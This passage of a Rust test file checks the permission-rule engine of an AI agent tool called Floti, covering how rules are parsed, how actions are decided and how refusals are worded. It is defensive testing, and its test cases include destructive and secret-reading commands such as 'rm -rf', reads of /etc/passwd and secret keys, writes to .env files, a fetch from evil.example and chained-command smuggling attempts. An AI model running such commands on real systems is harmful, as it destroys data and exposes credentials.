/// disallowed tools, each family's commands and tools as the adapter
/// renders them, and the spellings agent files use.
#[test]
fn every_rule_in_use_today_reads_as_a_floti_rule() {
    let shipped = [
        include_str!("../../agent_definitions/shipped/lead.md"),
        include_str!("../../agent_definitions/shipped/researcher.md"),
        include_str!("../../agent_definitions/shipped/reviewer.md"),
        include_str!("../../agent_definitions/shipped/worker.md"),
    ];
    let mut in_use: Vec<String> = shipped
        .iter()
        .flat_map(|file| file.lines())
        .filter_map(|line| {
            line.strip_prefix("disallowed_tools:")
                .or_else(|| line.strip_prefix("allowed_tools:"))
        })
        .flat_map(|list| list.split(','))
        .map(|rule| rule.trim().to_owned())
        .collect();
    // The shipped agents' rules are in Floti's grammar.
    assert!(in_use.contains(&"write(./**)".to_owned()), "{in_use:?}");
    let commands = crate::server::floti_agents::COMMANDS
        .iter()
        .copied()
        .chain([
            "floti desktop open",
            "floti desktop settings",
            "floti desktop set",
            "floti desktop status",
            "floti desktop log",
            "floti desktop panels",
            "floti desktop arrange",
            "floti desktop retry",
            "floti desktop plugin",
            "floti desktop pi",
            "floti desktop local-models",
            "floti restart",
            "floti session title",
            "floti session notify",
            "floti session share",
            "floti session unshare",
            "floti session read",
            "floti session history",
            "floti session resume",
            "floti session rename",
            "floti session stop",
            "floti session level",
            "floti session projects",
            "floti session profiles",
            "floti session workspace",
        ]);
    in_use.extend(commands.map(|command| format!("Bash({command}:*)")));
    in_use.extend(
        ["agents_start", "agents_report", "browser_snapshot", "get"]
            .map(|tool| format!("mcp__floti-x__{tool}")),
    );
    in_use.extend(
        [
            "Read",
            "Write",
            "Edit",
            "NotebookEdit",
            "WebFetch",
            "WebSearch",
            "Bash(git status:*)",
            "Bash(rm:*)",
        ]
        .map(String::from),
    );
    for text in &in_use {
        let rule = Rule::parse(text).unwrap_or_else(|e| panic!("{e}"));
        assert_eq!(Rule::parse(&rule.to_string()).unwrap(), rule, "{text}");
    }
    // A family's command allows itself and its arguments, never a sibling.
    let set = rules("allow: Bash(floti agent start:*)");
    assert_eq!(
        decide(
            &set,
            DontAsk,
            &posix(),
            &command("floti agent start --name x")
        ),
        Allow
    );
    assert_eq!(
        decide(&set, DontAsk, &posix(), &command("floti agent run -- rm x")),
        Deny
    );
    assert_eq!(
        decide(
            &set,
            DontAsk,
            &posix(),
            &command("floti agent start; floti agent run x")
        ),
        Deny
    );
}

#[test]
fn an_empty_rule_set_leaves_everything_to_the_mode() {
    assert!(RuleSet::default().is_empty());
    assert!(RuleSet::parse("# nothing\n\n").unwrap().is_empty());
    for mode in MODES {
        assert_eq!(
            decide(&RuleSet::default(), mode, &posix(), &read("a")),
            match mode {
                Auto => Defer,
                _ => Allow,
            }
        );
    }
}

// Why: what a refusal names.

/// The sentence a refusal of `action` gives under `text`'s rules in `mode`,
/// on POSIX folders.
fn refusal(text: &str, mode: PermissionMode, action: &Action) -> String {
    let verdict = judge(&rules(text), mode, &posix(), action);
    assert_eq!(verdict.decision, Deny, "{action:?} in {mode:?}");
    verdict.reason.expect("a refusal has a reason").to_string()
}

#[test]
fn a_deny_rule_is_quoted_as_written_with_the_command_part_it_refused() {
    let text = "deny: command(rm -rf *), read(/etc/**), write(**/.env), web(search), \
                web(evil.example), tool(floti-agents/agents_send), tool(Mine)";
    let cases = [
        (
            command("rm -rf build"),
            "Floti refused it: rm -rf build matches this session's rule command(rm -rf *).",
        ),
        (
            read("/etc/passwd"),
            "Floti refused it: reading /etc/passwd matches this session's rule read(/etc/**).",
        ),
        (
            write("app/.env"),
            "Floti refused it: writing to app/.env matches this session's rule write(**/.env).",
        ),
        (
            Action::Web(WebAction::Search),
            "Floti refused it: a web search matches this session's rule web(search).",
        ),
        (
            fetch("https://evil.example/a"),
            "Floti refused it: fetching https://evil.example/a matches this session's rule \
             web(evil.example).",
        ),
        (
            served("floti-agents", "agents_send"),
            "Floti refused it: the tool floti-agents/agents_send matches this session's rule \
             tool(floti-agents/agents_send).",
        ),
        (
            own_tool("Mine"),
            "Floti refused it: the tool Mine matches this session's rule tool(Mine).",
        ),
    ];
    for mode in MODES {
        for (action, why) in &cases {
            assert_eq!(refusal(text, mode, action), *why, "{mode:?}");
        }
    }
}

#[test]
fn a_line_names_the_part_as_written_through_a_wrapper_a_script_or_a_redirection() {
    let text = "deny: command(rm -rf *), write(**/.env)";
    let cases = [
        (
            "sudo rm -rf build",
            "Floti refused it: sudo rm -rf build matches this session's rule command(rm -rf *).",
        ),
        (
            "bash -c 'rm -rf build'",
            "Floti refused it: rm -rf build matches this session's rule command(rm -rf *).",
        ),
        (
            "echo x > app/.env",
            "Floti refused it: writing to app/.env matches this session's rule write(**/.env).",
        ),
    ];
    for (line, why) in cases {
        assert_eq!(refusal(text, Manual, &command(line)), why);
    }
}

#[test]
fn the_first_refused_part_of_a_line_is_the_one_named() {
    let text = "deny: command(rm *), write(/tmp/**)";
    assert_eq!(
        refusal(text, Manual, &command("rm a > /tmp/x && rm b")),
        "Floti refused it: rm a matches this session's rule command(rm *)."
    );
    assert_eq!(
        refusal(text, Manual, &command("ls > /tmp/x && rm b")),
        "Floti refused it: writing to /tmp/x matches this session's rule write(/tmp/**)."
    );
}

#[test]
fn a_path_floti_cannot_place_under_a_deny_rule_says_to_use_a_literal_path() {
    let text = "deny: write(/home/some one/launch/**), read(/srv/secret/**)";
    assert_eq!(
        refusal(
            text,
            Manual,
            &command(r#"pnpm dev --drive > "$TEMP/dev.out""#)
        ),
        "Floti refused it: it writes to \"$TEMP/dev.out\", a path Floti cannot resolve, and \
         this session's rule write(/home/some one/launch/**) refuses writes it might reach. \
         Write to a literal path instead."
    );
    // A relative path after a `cd`.
    assert_eq!(
        refusal(text, Manual, &command("cd /srv && cat < secret/key")),
        "Floti refused it: it reads secret/key, a path Floti cannot resolve, and this \
         session's rule read(/srv/secret/**) refuses reads it might reach. Read a literal path \
         instead."
    );
    // A rule over every path names an unplaced one surely.
    assert_eq!(
        refusal("deny: write(**)", Manual, &command("echo x > $OUT")),
        "Floti refused it: writing to $OUT matches this session's rule write(**)."
    );
}

#[test]
fn a_line_floti_cannot_read_names_the_splitters_reason_and_the_deny_rule() {
    assert_eq!(
        refusal("deny: command(diff *)", Auto, &command("diff <(ls a) b")),
        "Floti refused it: Floti cannot read diff <(ls a) b (process substitution), and this \
         session's rule command(diff *) might name a command in it. Run its commands as plain \
         separate commands instead."
    );
    assert_eq!(
        refusal("deny: command(*)", Manual, &command("cat <(pwd)")),
        "Floti refused it: Floti cannot read cat <(pwd) (process substitution), and this \
         session's rule command(*) might name a command in it. Run its commands as plain \
         separate commands instead."
    );
}

#[test]
fn the_mode_that_refused_is_named_as_the_ui_names_it() {
    assert_eq!(
        refusal("", Plan, &command("cargo build")),
        "Floti refused it: Plan mode allows no command that no rule allows: cargo build."
    );
    assert_eq!(
        refusal("", Plan, &write("notes.md")),
        "Floti refused it: Plan mode allows no write that no rule allows: writing to notes.md."
    );
    // An unreadable line no rule refuses is refused by the mode.
    assert_eq!(
        refusal("", Plan, &command("cat <(pwd)")),
        "Floti refused it: Plan mode allows no command that no rule allows: cat <(pwd)."
    );
    assert_eq!(
        refusal("", DontAsk, &read("/anywhere")),
        "Floti refused it: Don't ask mode allows no read outside the session's folders that no rule allows: reading /anywhere."
    );
    assert_eq!(
        refusal("", DontAsk, &served("x", "y")),
        "Floti refused it: Don't ask mode allows only what a rule allows: the tool x/y."
    );
}

#[test]
fn a_quoted_action_is_cut_to_160_characters() {
    let long = format!("rm {}", "é".repeat(400));
    let why = refusal("deny: command(rm *)", Manual, &command(&long));
    let quoted: String = long.chars().take(QUOTE_LIMIT).collect();
    assert_eq!(
        why,
        format!("Floti refused it: {quoted}\u{2026} matches this session's rule command(rm *).")
    );
}

#[test]
fn a_reason_comes_with_exactly_every_deny_and_ask() {
    let text = "allow: command(git status *), read(/srv/**)\n\
                ask: command(git push *), web(example.com)\n\
                deny: command(rm *), write(/home/some one/launch/**), tool(Mine)";
    let actions = [
        command("git status"),
        command("git push origin"),
        command("rm -rf x"),
        command("make"),
        command("cat <(pwd)"),
        command("echo x > $TEMP/x"),
        read("/srv/a"),
        read("/elsewhere"),
        write("notes.md"),
        fetch("https://example.com/"),
        Action::Web(WebAction::Search),
        own_tool("Mine"),
        own_tool("Other"),
    ];
    for mode in MODES {
        for action in &actions {
            let verdict = judge(&rules(text), mode, &posix(), action);
            assert_eq!(
                verdict.reason.is_some(),
                matches!(verdict.decision, Deny | Ask),
                "{mode:?} {action:?}"
            );
        }
    }
}
